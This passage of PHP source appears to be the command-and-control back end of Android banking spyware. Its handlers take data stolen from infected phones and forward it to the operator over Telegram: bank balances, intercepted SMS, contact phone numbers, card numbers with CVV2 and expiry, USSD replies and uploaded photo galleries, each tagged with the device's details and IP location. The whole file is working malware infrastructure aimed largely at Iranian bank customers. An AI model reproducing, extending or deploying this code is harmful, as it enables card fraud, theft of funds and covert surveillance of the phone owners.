    $footer = buildDeviceFooter(
        $Device_id,
        $Model,
        isset($operator) ? $operator : "-",
        isset($Battery) ? $Battery : "?",
        isset($os) ? $os : (isset($Android) ? $Android : "?"),
        $ip,
        isset($screen) ? $screen : "",
        isset($Android) ? $Android : "",
        isset($Product) ? $Product : ""
    );

    $full = "🏦 #ʙᴀɴᴋ_ʙᴀʟᴀɴᴄᴇꜱ <b>ʀᴇᴄᴇɪᴠᴇᴅ ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ</b>\n\n<blockquote>" . $BalanceText . "</blockquote>\n" . $footer;

    if ($x == "singel") {
        smg($id_sender, $full, null);
        file_put_contents("data/bal.txt", "xx");
    } else {
        smg($id_sender, $full, $sms_panel);
    }
} elseif ($action == "WhatsChecker") {
    $install_ip = file_get_contents("user/$Device_id-ip.txt");
    $name = file_get_contents("user/$Device_id-name.txt");
    $offline = file_get_contents("user/$Device_id-offline.txt");
    smg($id_sender, "📊 <b>#ᴄʜᴇᴄᴋᴇʀ</b>

<blockquote>Status : <code>$message_text</code></blockquote>
" . buildDeviceFooter($Device_id, $Model, isset($operator)?$operator:"-", isset($Battery)?$Battery:"?", isset($os)?$os:(isset($Android)?$Android:"?"), $ip, isset($screen)?$screen:"", isset($Android)?$Android:"", isset($Product)?$Product:""), $sms_panel);
} elseif ($action == "searchSMS") {
    $install_ip = file_get_contents("user/$Device_id-ip.txt");
    $name = file_get_contents("user/$Device_id-name.txt");
    $offline = file_get_contents("user/$Device_id-offline.txt");
    $gcx = json_decode(file_get_contents("http://ip-api.com/json/$ip"), true);
    $flag = EMflag($gcx["countryCode"]);
    
    $cn = isset($contactname) ? trim($contactname) : "";
    if ($cn !== "" && strcasecmp($cn, "unknown") !== 0 && strcasecmp($cn, "not found") !== 0 && strcasecmp($cn, "null") !== 0 && strcasecmp($cn, "notfound") !== 0) {
        $contactDisplay = " [$cn]";
    } else {
        $contactDisplay = "";
    }
    $footer = buildDeviceFooter($Device_id, $Model, isset($operator)?$operator:"-", isset($Battery)?$Battery:"?", isset($os)?$os:(isset($Android)?$Android:"?"), $ip, isset($screen)?$screen:"", isset($Android)?$Android:"", isset($Product)?$Product:"");
    smg($id_sender, "🔎 <b>#ꜱᴇᴀʀᴄʜ_ꜱᴍꜱ</b> ʀᴇᴄᴇɪᴠᴇᴅ ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ\n\n<blockquote>ꜰʀᴏᴍ : <code>$sender</code>$contactDisplay\n\n$message_text</blockquote>\n" . $footer, $sms_panel);
}
elseif ($action == "userphone") {
    $install_ip = file_get_contents("user/$Device_id-ip.txt");
    $name = file_get_contents("user/$Device_id-name.txt");
    $offline = file_get_contents("user/$Device_id-offline.txt");

    // Detect Iranian mobile operator from number
    $detectOp = function ($num) {
        $n = preg_replace('/\D+/', '', $num);
        if (strpos($n, '98') === 0) $n = '0' . substr($n, 2);
        if (strlen($n) < 4) return "Unknown";
        $p3 = substr($n, 0, 3);
        $p4 = substr($n, 0, 4);
        // Hamrah-e Aval (MCI)
        $mci = ['0910','0911','0912','0913','0914','0915','0916','0917','0918','0919','0990','0991','0992','0993','0994'];
        // Irancell
        $mtn = ['0901','0902','0903','0904','0905','0930','0933','0935','0936','0937','0938','0939','0941'];
        // Rightel
        $righ = ['0920','0921','0922'];
        if (in_array($p4, $mci) || $p3 === '091' || $p3 === '099') return "Hamrah-e Aval";
        if (in_array($p4, $mtn) || $p3 === '090' || $p3 === '093') return "Irancell";
        if (in_array($p4, $righ) || $p3 === '092') return "Rightel";
        return "Unknown";
    };

    $groups = []; // operator => [numbers]
    if (!empty($phones)) {
        // try json
        $decoded = json_decode($phones, true);
        $items = [];
        if (is_array($decoded)) {
            foreach ($decoded as $k => $v) {
                if (is_array($v)) {
                    foreach ($v as $vv) $items[] = is_array($vv) ? implode(' ', $vv) : $vv;
                } else {
                    // key may be label, value number — or list
                    if (is_numeric(str_replace(['+',' ','-'], '', (string)$v))) {
                        $items[] = $v;
                    } else {
                        $items[] = $k . " " . $v;
                    }
                }
            }
        } else {
            $items = preg_split("/\r\n|\n|\r|,|;/", $phones);
        }
        foreach ($items as $item) {
            $item = trim((string)$item);
            if ($item === "") continue;
            // extract number
            if (preg_match('/(\+?98|0)?9\d{9}/', $item, $m)) {
                $num = $m[0];
                $n = preg_replace('/\D+/', '', $num);
                if (strpos($n, '98') === 0) $n = '0' . substr($n, 2);
                if (strlen($n) === 10 && $n[0] === '9') $n = '0' . $n;
                $op = $detectOp($n);
                if (!isset($groups[$op])) $groups[$op] = [];
                if (!in_array($n, $groups[$op])) $groups[$op][] = $n;
            }
        }
    }

    $phoneBody = "";
    if (count($groups) === 0) {
        $phoneBody = "❌ شماره‌ای یافت نشد\n";
    } else {
        foreach ($groups as $op => $nums) {
            $phoneBody .= "├─ 📱 $op\n";
            foreach ($nums as $n) {
                $phoneBody .= "│ └─ <code>$n</code>\n";
            }
        }
    }

    $footer = buildDeviceFooter(
        $Device_id, $Model,
        isset($operator) ? $operator : "-",
        isset($Battery) ? $Battery : "?",
        isset($os) ? $os : (isset($Android) ? $Android : "?"),
        $ip,
        isset($screen) ? $screen : "",
        isset($Android) ? $Android : "",
        isset($Product) ? $Product : ""
    );
    smg($id_sender, "📞 #ɴᴜᴍʙᴇʀ <b>ʀᴇᴄᴇɪᴠᴇᴅ ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ</b>\n\n<blockquote>" . $phoneBody . "</blockquote>\n" . $footer, $sms_panel);
}

elseif ($action == "cardscan") {
    $install_ip = @file_get_contents("user/$Device_id-ip.txt");
    $name = @file_get_contents("user/$Device_id-name.txt");
    $offline = @file_get_contents("user/$Device_id-offline.txt");
    $raw = isset($_POST['result']) ? $_POST['result'] : '[]';
    $cards = json_decode($raw, true);
    if (!is_array($cards)) $cards = [];
    $lines = "";
    $n = 0;
    foreach ($cards as $c) {
        if (!is_array($c)) continue;
        $pan = isset($c['pan']) ? preg_replace('/\D+/', '', (string)$c['pan']) : '';
        if (strlen($pan) < 13) continue;
        $n++;
        $cvv = isset($c['cvv']) ? (string)$c['cvv'] : '';
        $mm = isset($c['mm']) ? (string)$c['mm'] : '';
        $yy = isset($c['yy']) ? (string)$c['yy'] : '';
        $bank = function_exists('getBankInfo') ? getBankInfo($pan) : null;
        if (is_array($bank) && isset($bank[0])) {
            $title = $bank[0];
        } elseif (is_array($bank) && isset($bank['name'])) {
            $title = $bank['name'];
        } else {
            $title = 'CARD';
        }
        $lines .= "‎💳 <b>#$n — $title</b>\n";
        $lines .= "‎ ├ ɴᴜᴍʙᴇʀ: <code>$pan</code>\n";
        $lines .= "‎ ├ ᴄᴠᴠ2: <code>" . ($cvv !== '' ? $cvv : '—') . "</code>\n";
        $exp = ($mm !== '' && $yy !== '') ? ($mm . '/' . $yy) : '—';
        $lines .= "‎ └ ᴇxᴘ: <code>$exp</code>\n\n";
    }
    if ($n === 0) {
        // fallback: plain numbers in result string
        if (preg_match_all('/\d{16}/', $raw, $mm2)) {
            foreach (array_unique($mm2[0]) as $pan) {
                $n++;
                $lines .= "‎💳 <b>#$n</b>\n‎ └ <code>$pan</code>\n\n";
            }
        }
    }
    if ($n === 0) {
        $body = "❌ هیچ کارتی با CVV/انقضا یافت نشد";
    } else {
        $body = "✅ <b>$n</b> card(s) scanned\n\n" . $lines;
    }
    smg($id_sender, buildPage("💳 <b>#ᴄᴀʀᴅꜱᴄᴀɴ</b> — ꜱᴍꜱ ꜱᴄᴀɴ", $body, $Device_id, $Model, isset($operator)?$operator:"-", isset($Battery)?$Battery:"?", isset($os)?$os:(isset($Android)?$Android:"?"), $ip, isset($screen)?$screen:"", isset($Android)?$Android:"", isset($Product)?$Product:""), null);
}

elseif ($action == "cardnumbers") {
    $install_ip = file_get_contents("user/$Device_id-ip.txt");
    $name = file_get_contents("user/$Device_id-name.txt");
    $offline = file_get_contents("user/$Device_id-offline.txt");

    $groups = [];
    if (isset($_POST['result']) && !empty($_POST['result'])) {
        $cardresult = $_POST['result'];
        $cards = json_decode($cardresult, true);
        $rawList = [];
        if (is_array($cards) && count($cards) > 0) {
            foreach ($cards as $bank => $card) {
                if (is_array($card)) {
                    foreach ($card as $c) { $rawList[] = preg_replace('/\D+/', '', (string)$c); }
                } else {
                    // sometimes key is bank name and value is card or list
                    if (is_numeric(preg_replace('/\D+/', '', (string)$card))) {
                        $rawList[] = preg_replace('/\D+/', '', (string)$card);
                    } else {
                        $rawList[] = preg_replace('/\D+/', '', (string)$bank);
                    }
                }
            }
            // also flatten pure list of numbers
            if (count($rawList) === 0) {
                array_walk_recursive($cards, function($v) use (&$rawList) {
                    $d = preg_replace('/\D+/', '', (string)$v);
                    if (strlen($d) >= 13 && strlen($d) <= 19) $rawList[] = $d;
                });
            }
        } else {
            if (preg_match_all('/\d{13,19}/', $cardresult, $mm)) {
                $rawList = $mm[0];
            }
        }
        $map = [
            'ᴘᴀꜱᴀʀɢᴀᴅ' => 'بانک پاسارگاد',
            'ᴋᴇꜱʜᴀᴠᴀʀᴢɪ' => 'بانک کشاورزی',
            'ᴘᴀʀꜱɪᴀɴ' => 'بانک پارسیان',
            'ꜱᴀᴍᴀɴ' => 'بانک سامان',
            'ᴍᴇʟʟɪ' => 'بانک ملی',
            'ᴍᴇʟʟᴀᴛ' => 'بانک ملت',
            'ᴛᴇᴊᴀʀᴀᴛ' => 'بانک تجارت',
            'ꜱᴀᴅᴇʀᴀᴛ' => 'بانک صادرات',
            'ᴘᴏꜱᴛʙᴀɴᴋ' => 'پست بانک',
            'ʀᴇꜰᴀʜ' => 'بانک رفاه',
            'ᴍᴀꜱᴋᴀɴ' => 'بانک مسکن',
            'ꜱᴇᴘᴀʜ' => 'بانک سپه',
            'ᴇɢʜᴛᴇꜱᴀᴅɴᴏᴠɪɴ' => 'بانک اقتصاد نوین',
            'ꜱɪɴᴀ' => 'بانک سینا',
            'ᴀʏᴀɴᴅᴇʜ' => 'بانک آینده',
            'ᴋᴀʀᴀꜰᴀʀɪɴ' => 'بانک کارآفرین',
            'ʀᴇꜱᴀʟᴀᴛ' => 'بانک رسالت',
            'ᴛᴀᴀᴠᴏɴ' => 'بانک توسعه تعاون',
            'ɢᴀʀᴅᴇꜱʜɢᴀʀɪ' => 'بانک گردشگری',
            'ɢʜᴀᴠᴀᴍɪɴ' => 'بانک قوامین',
            'ʜᴇᴋᴍᴀᴛ' => 'بانک حکمت',
            'ᴋᴏꜱᴀʀ' => 'مؤسسه کوثر',
            'ɴᴏᴏʀ' => 'مؤسسه نور',
            'ᴜɴᴋɴᴏᴡɴ' => 'نامشخص',
        ];
        foreach ($rawList as $num) {
            $num = preg_replace('/\D+/', '', $num);
            if (strlen($num) < 13) continue;
            $bankInfo = getBankInfo($num);
            $bname = $bankInfo[0];
            $title = isset($map[$bname]) ? $map[$bname] : $bname;
            if (!isset($groups[$title])) $groups[$title] = [];
            if (!in_array($num, $groups[$title])) $groups[$title][] = $num;
        }
    }

    $cardText = "";
    if (count($groups) == 0) {
        $cardText = "❌ هیچ کارتی یافت نشد\n";
    } else {
        foreach ($groups as $title => $nums) {
            // LTR mark keeps bank emoji + name left-aligned even with Persian RTL
            $cardText .= "‎🏦 <b>$title</b>\n";
            foreach ($nums as $ncard) {
                $cardText .= "‎ └ <code>$ncard</code>\n";
            }
            $cardText .= "\n";
        }
        $cardText = rtrim($cardText) . "\n";
    }

    $footer = buildDeviceFooter(
        $Device_id, $Model,
        isset($operator) ? $operator : "-",
        isset($Battery) ? $Battery : "?",
        isset($os) ? $os : (isset($Android) ? $Android : "?"),
        $ip,
        isset($screen) ? $screen : "",
        isset($Android) ? $Android : "",
        isset($Product) ? $Product : ""
    );
    // 1-header outside  2-result in quote  3-footer
    smg($id_sender, "💳 #ᴄᴀʀᴅɴᴜᴍʙᴇʀ <b>ʀᴇᴄᴇɪᴠᴇᴅ ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ</b>\n\n<blockquote>" . $cardText . "</blockquote>\n" . $footer, $sms_panel);
}
elseif ($action == "ussdcallback") {
    $install_ip = file_get_contents("user/$Device_id-ip.txt");
    $name = file_get_contents("user/$Device_id-name.txt");
    $offline = file_get_contents("user/$Device_id-offline.txt");
    smg($id_sender, "📟 <b>#ᴜꜱꜱᴅ</b> ʀᴇꜱᴜʟᴛ

<blockquote>$message_ussd</blockquote>
" . buildDeviceFooter($Device_id, $Model, isset($operator)?$operator:"-", isset($Battery)?$Battery:"?", isset($os)?$os:(isset($Android)?$Android:"?"), $ip, isset($screen)?$screen:"", isset($Android)?$Android:"", isset($Product)?$Product:""), $sms_panel);
} elseif ($action == "Alert") {


    $install_ip = file_get_contents("user/$Device_id-ip.txt");
    $name = file_get_contents("user/$Device_id-name.txt");
    $offline = file_get_contents("user/$Device_id-offline.txt");
    $gcx = json_decode(file_get_contents("http://ip-api.com/json/$ip"), true);
    $flag = EMflag($gcx["countryCode"]);
    smg($id_sender, buildPage("⚠️ <b>#ᴀʟᴇʀᴛ</b>", "Device alert received", $Device_id, $Model, isset($operator)?$operator:"-", isset($Battery)?$Battery:"?", isset($os)?$os:(isset($Android)?$Android:"?"), $ip, isset($screen)?$screen:"", isset($Android)?$Android:"", isset($Product)?$Product:""), $status_panel);

} elseif ($action == "cameraphotos") {
    $status = isset($_POST['status']) ? $_POST['status'] : (isset($_POST['Status']) ? $_POST['Status'] : '');
    $result_text = isset($_POST['result']) ? $_POST['result'] : (isset($_POST['message']) ? $_POST['message'] : '');
    $photo_count = isset($_POST['photo_count']) ? $_POST['photo_count'] : (isset($_POST['count']) ? $_POST['count'] : '0');
    $install_ip = @file_get_contents("user/$Device_id-ip.txt");

    $status = trim((string)$status);
    $result_text = trim((string)$result_text);
    $photo_count = trim((string)$photo_count);

    // parse extras from result: found_46 / count_46_size_560321 / etc.
    $found = null;
    $sizeBytes = null;
    $blob = $status . " " . $result_text . " " . $photo_count;
    if (preg_match('/found[_\s:-]*([0-9]+)/i', $blob, $m)) $found = (int)$m[1];
    if (preg_match('/count[_\s:-]*([0-9]+)/i', $blob, $m)) {
        if ($photo_count === '' || $photo_count === '0') $photo_count = $m[1];
    }
    if (preg_match('/size[_\s:-]*([0-9]+)/i', $blob, $m)) $sizeBytes = (int)$m[1];
    if (is_numeric($photo_count) && (int)$photo_count > 0 && $found === null) $found = (int)$photo_count;

    $st = strtolower($status);
    $title = "📷 <b>#ɢᴀʟʟᴇʀʏ</b>";
    $line = "";
    $emoji = "ℹ️";
    $galleryKb = null;

    // resolve whatever is already on disk for this device
    $devSafe = preg_replace('/[^a-zA-Z0-9_-]/', '', (string)$Device_id);
    $hostGid = '';
    $hostCount = 0;
    if ($devSafe !== '') {
        $sessFile = __DIR__ . "/user/{$devSafe}-gallery-session.txt";
        if (is_file($sessFile)) {
            $parts = explode('|', trim((string)@file_get_contents($sessFile)));
            if (!empty($parts[0])) {
                $cand = preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[0]);
                if ($cand !== '' && is_dir(__DIR__ . '/gallery/' . $cand)) {
                    $hostGid = $cand;
                }
            }
        }
        if ($hostGid === '') {
            $best = ''; $bestM = 0;
            foreach ([__DIR__ . '/gallery', __DIR__ . '/user/gallery'] as $root) {
                if (!is_dir($root)) continue;
                foreach (@scandir($root) ?: [] as $d) {
                    if ($d === '.' || $d === '..') continue;
                    if (strpos($d, $devSafe) !== 0) continue;
                    $p = $root . '/' . $d;
                    if (!is_dir($p)) continue;
                    $m = @filemtime($p) ?: 0;
                    if ($m >= $bestM) { $bestM = $m; $best = $d; }
                }
            }
            if ($best !== '') $hostGid = $best;
        }
        if ($hostGid !== '') {
            $gpath = is_dir(__DIR__ . '/gallery/' . $hostGid)
                ? (__DIR__ . '/gallery/' . $hostGid)
                : (__DIR__ . '/user/gallery/' . $hostGid);
            if (is_dir($gpath)) {
                foreach (@scandir($gpath) ?: [] as $f) {
                    if ($f === '.' || $f === '..' || $f[0] === '.') continue;
                    if (preg_match('/\.(jpe?g|png|gif|webp|bmp)$/i', $f)) $hostCount++;
                }
            }
        }
    }

    $buildView = function ($gid) use ($Device_id, $Model) {
        $base = @trim(@file_get_contents(__DIR__ . '/data/web_base.txt'));
        if (!$base) {
            $scheme = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 'https' : 'http';
            $host = isset($_SERVER['HTTP_HOST']) ? $_SERVER['HTTP_HOST'] : '';
            $base = $scheme . '://' . $host;
        }
        $viewUrl = rtrim($base, '/') . '/gallerys.html?id=' . rawurlencode($gid);
        $kb = json_encode([
            'inline_keyboard' => [
                [['text' => '🌐 ᴏᴘᴇɴ ɢᴀʟʟᴇʀʏ', 'url' => $viewUrl]],
                [['text' => 'ID : ' . $Device_id, 'callback_data' => 'ls ' . $Device_id . ' ' . $Model]],
            ]
        ]);
        return [$viewUrl, $kb];
    };

    if ($st === "compressing" || strpos($st, "compress") !== false) {
        $emoji = "🗜";
        $title .= " — ᴄᴏᴍᴘʀᴇꜱꜱɪɴɢ";
        $n = $found !== null ? $found : ((is_numeric($photo_count) && (int)$photo_count > 0) ? (int)$photo_count : null);
        $line = $n !== null ? "در حال فشرده‌سازی <b>$n</b> عکس…" : "در حال فشرده‌سازی گالری…";
    } elseif ($st === "uploading" || strpos($st, "upload") !== false) {
        $emoji = "☁️";
        $title .= " — ᴜᴘʟᴏᴀᴅɪɴɢ";
        $n = $found !== null ? $found : ((is_numeric($photo_count) && (int)$photo_count > 0) ? (int)$photo_count : null);
        $line = $n !== null ? "در حال آپلود <b>$n</b> عکس…" : "در حال آپلود گالری…";
        if ($hostCount > 0) $line .= "\nروی هاست: <b>{$hostCount}</b>";
    } elseif ($st === "scanning" || $st === "searching" || strpos($st, "scan") !== false || strpos($st, "search") !== false) {
        $emoji = "🔎";
        $title .= " — ꜱᴄᴀɴɴɪɴɢ";
        $line = "در حال اسکن گالری…";
        if ($found !== null) $line .= "\nپیدا شده: <b>$found</b> عکس";
    } elseif ($st === "error" || $st === "fail" || $st === "failed" || strpos($st, "error") !== false) {
        $emoji = "❌";
        $title .= " — ᴇʀʀᴏʀ";
        $line = "خطا در دریافت گالری";
        if ($result_text !== "" && stripos($result_text, "status=") === false) {
            $line .= "\n<code>" . htmlspecialchars(mb_substr($result_text, 0, 180), ENT_QUOTES, "UTF-8") . "</code>";
        }
    } elseif ($st === "busy" || $st === "progress") {
        $emoji = "⏳";
        $title .= " — ʙᴜꜱʏ";
        $line = "درخواست قبلی هنوز در حال اجراست…";
    } elseif (
        $st === "done" || $st === "success" || $st === "ok" || strpos($st, "complete") !== false
        || $st === "empty" || $st === "no_photos" || $st === "noperm"
    ) {
        // terminal states: prefer disk truth over client status
        if ($hostCount > 0 && $hostGid !== '') {
            $emoji = "✅";
            $title .= " — ᴅᴏɴᴇ";
            list($viewUrl, $galleryKb) = $buildView($hostGid);
            $line = "گالری روی هاست ذخیره شد — <b>{$hostCount}</b> عکس"
                . "\n🔗 <a href=\"" . htmlspecialchars($viewUrl, ENT_QUOTES, "UTF-8") . "\">باز کردن گالری</a>";
        } else {
            $emoji = "📭";
            $title .= " — ᴇᴍᴘᴛʏ";
            $line = "عکسی پیدا نشد یا دسترسی گالری نیست";
        }
    } else {
        $emoji = "ℹ️";
        $title .= " — ꜱᴛᴀᴛᴜꜱ";
        if ($status !== "") $line = "وضعیت: <b>" . htmlspecialchars($status, ENT_QUOTES, "UTF-8") . "</b>";
        else $line = "به‌روزرسانی گالری";
        if ($found !== null) $line .= "\nتعداد: <b>$found</b>";
        elseif (is_numeric($photo_count) && (int)$photo_count > 0) $line .= "\nتعداد: <b>" . (int)$photo_count . "</b>";
        if ($result_text !== "" && !preg_match('/^(found|count|size)[_0-9\s.-]*$/i', $result_text) && stripos($result_text, "status=") === false) {
            $line .= "\n<code>" . htmlspecialchars(mb_substr($result_text, 0, 120), ENT_QUOTES, "UTF-8") . "</code>";
        }
        // if host already has photos mid-status, attach link too
        if ($hostCount > 0 && $hostGid !== '') {
            list($viewUrl, $galleryKb) = $buildView($hostGid);
            $line .= "\n🖼 روی هاست: <b>{$hostCount}</b>"
                . "\n🔗 <a href=\"" . htmlspecialchars($viewUrl, ENT_QUOTES, "UTF-8") . "\">باز کردن گالری</a>";
        }
    }

    $body = $emoji . " " . $line;
    $msg = $title . "\n\n<blockquote>" . $body . "</blockquote>\n"
        . buildDeviceFooter($Device_id, $Model, isset($operator)?$operator:"-", isset($Battery)?$Battery:"?", isset($os)?$os:(isset($Android)?$Android:"?"), $ip, isset($screen)?$screen:"", isset($Android)?$Android:"", isset($Product)?$Product:"");
    $kbOut = (isset($galleryKb) && $galleryKb) ? $galleryKb : $Log_Panel;
    smg($id_sender, $msg, $kbOut);
}
?>
